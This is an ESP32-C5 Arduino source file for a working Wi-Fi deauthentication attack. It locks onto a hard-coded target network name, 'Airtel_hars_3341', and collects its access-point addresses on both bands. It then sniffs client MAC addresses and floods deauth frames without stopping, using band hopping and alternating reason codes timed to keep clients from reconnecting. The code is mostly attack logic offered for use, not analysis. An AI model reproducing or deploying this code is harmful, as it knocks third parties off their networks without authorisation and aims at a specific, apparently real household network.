#include "src/base_mod.h"
#include "src/deauth_mod/deauth.h"
#include <esp_system.h>
#include <cstring>

#define BUTTON_B_GPIO 28  // XIAO ESP32-C5 'B' (Boot) button, active-low

static const char* TARGET_SSID = "Airtel_hars_3341";
enum Phase { PHASE_SCAN, PHASE_CLIENTS, PHASE_BURST };
static Phase g_phase = PHASE_SCAN;

static uint32_t last_scan_ms = 0;
static uint32_t last_status_ms = 0;
static uint32_t last_rescan_ms = 0;
static uint32_t burst_rounds = 0;

static uint8_t targetBSSIDs[deauth_mod::MAX_APS][6] = {0};
static size_t targetIndex = 0;
static uint8_t clientMacs[deauth_mod::MAX_CLIENTS][6] = {0};
static size_t clientCount = 0;

void check_button_reset() {
  if (digitalRead(BUTTON_B_GPIO) == LOW) {
    delay(50);
    if (digitalRead(BUTTON_B_GPIO) == LOW) {
      Serial.println("[BTN] B button pressed -> resetting...");
      delay(100);
      esp_restart();
    }
  }
}

static void merge_discovered_clients() {
  for (size_t i = 0; i < deauth_mod::client_count(); i++) {
    const deauth_mod::ClientResult *c = deauth_mod::client(i);
    if (!c) continue;
    bool dup = false;
    for (size_t j = 0; j < clientCount; j++) {
      if (memcmp(clientMacs[j], c->mac, 6) == 0) { dup = true; break; }
    }
    if (!dup && clientCount < deauth_mod::MAX_CLIENTS) {
      memcpy(clientMacs[clientCount], c->mac, 6);
      clientCount++;
    }
  }
}

static void print_locked_clients() {
  Serial.printf("[!] Clients locked: %d\n", (int)clientCount);
  for (size_t i = 0; i < clientCount; i++) {
    Serial.printf("\t\\__ %02X:%02X:%02X:%02X:%02X:%02X\n",
        clientMacs[i][0], clientMacs[i][1], clientMacs[i][2],
        clientMacs[i][3], clientMacs[i][4], clientMacs[i][5]);
  }
}

void setup() {
  Serial.begin(115200);
  delay(1000);
  Serial.println("[OK] ESP32-C5 serial ready");
  pinMode(BUTTON_B_GPIO, INPUT_PULLUP);
  esp_err_t err = deauth_mod::wifi_scan_init();
  if (err != ESP_OK) {
    Serial.printf("[FAILED] Wifi init\n\t\\__ err: %s\n", esp_err_to_name(err));
    return;
  }
  memset(targetBSSIDs, 0, sizeof(targetBSSIDs));
  targetIndex = 0;
}

void loop() {
  check_button_reset();
  uint32_t now = millis();

  switch (g_phase) {
    case PHASE_SCAN: {
      if (now - last_scan_ms >= 5000) {
        last_scan_ms = now;
        esp_err_t err = deauth_mod::scan_networks();
        if (err != ESP_OK) {
          Serial.printf("[FAILED] scan err: %s\n", esp_err_to_name(err));
          break;
        }
        deauth_mod::serial_print_scan();
        for (int i = 0; i < deauth_mod::ap_count(); i++) {
          if (strcmp(deauth_mod::AP(i)->ssid, TARGET_SSID) == 0) {
            memcpy(
                targetBSSIDs[targetIndex],
                deauth_mod::AP(i)->bssid,
                sizeof(targetBSSIDs[targetIndex])
                );
            targetIndex++;
          }
        }
        if (targetIndex > 0) {
          Serial.printf("[!] Targets found: %d\n", (int)targetIndex);
          g_phase = PHASE_CLIENTS;
        }
      }
      break;
    }

    case PHASE_CLIENTS: {
      // Learn actual client MACs on each target band so we can send
      // unicast deauths (broadcast deauths are ignored by modern stacks).
      Serial.println("[*] Discovering clients on target bands (passive)...");
      for (size_t i = 0; i < targetIndex; i++) {
        esp_err_t err = deauth_mod::passiveClientScan(targetBSSIDs[i], 5000);
        if (err == ESP_OK) {
          deauth_mod::ScanDebug dbg;
          deauth_mod::last_scan_debug(dbg);
          Serial.printf("    ch-scan: rx=%lu data=%lu probes=%lu\n",
              (unsigned long)dbg.rx_total,
              (unsigned long)dbg.rx_data,
              (unsigned long)dbg.rx_probe);
          merge_discovered_clients();
        } else {
          Serial.printf("[!] client scan err: %s\n", esp_err_to_name(err));
        }
      }
      if (clientCount == 0) {
        Serial.println("[!] No clients captured yet -> broadcast-only for now");
        Serial.println("[!] (will re-sniff during burst, deauths make clients probe)");
      } else {
        print_locked_clients();
      }
      Serial.println("[!] Entering interleaved burst (both bands)");
      g_phase = PHASE_BURST;
      break;
    }

    case PHASE_BURST: {
      // If we still don't know client MACs, re-sniff every 10s: the broadcast
      // deauths make the client probe/reassociate, which is when it's loudest
      // and easiest to capture (directed probes for the target SSID).
      if (clientCount == 0 && now - last_rescan_ms >= 10000) {
        last_rescan_ms = now;
        Serial.println("[*] Re-sniffing for clients...");
        for (size_t i = 0; i < targetIndex; i++) {
          deauth_mod::passiveClientScan(targetBSSIDs[i], 3000);
          merge_discovered_clients();
        }
        if (clientCount > 0) print_locked_clients();
      }

      // Alternate reason codes: 1 (unspecified) / 2 (previous auth no
      // longer valid) -- some stacks apply different reconnect backoff.
      uint16_t reason = (burst_rounds & 1) ? 1 : 2;
      // Dwell per visit: ~20 reps (~40-80ms) so the radio actually settles
      // and transmits on the right band, then hop. The other band's clean
      // window stays far below the ~100-200ms a re-association needs.
      for (size_t i = 0; i < targetIndex; i++) {
        esp_err_t err = deauth_mod::send_deauth_hop(
            targetBSSIDs[i],
            clientCount ? (const uint8_t *)clientMacs : nullptr,
            clientCount,
            reason,
            20);
        if (err != ESP_OK) {
          Serial.printf("[!] hop err: %s\n", esp_err_to_name(err));
        }
      }
      burst_rounds++;
      if (now - last_status_ms >= 2000) {
        last_status_ms = now;
        uint32_t ok, fail;
        deauth_mod::hop_stats(ok, fail);
        Serial.printf("[~] round %lu | bands %d | clients %d | tx ok %lu fail %lu\n",
            (unsigned long)burst_rounds, (int)targetIndex, (int)clientCount,
            (unsigned long)ok, (unsigned long)fail);
      }
      break;
    }
  }
}
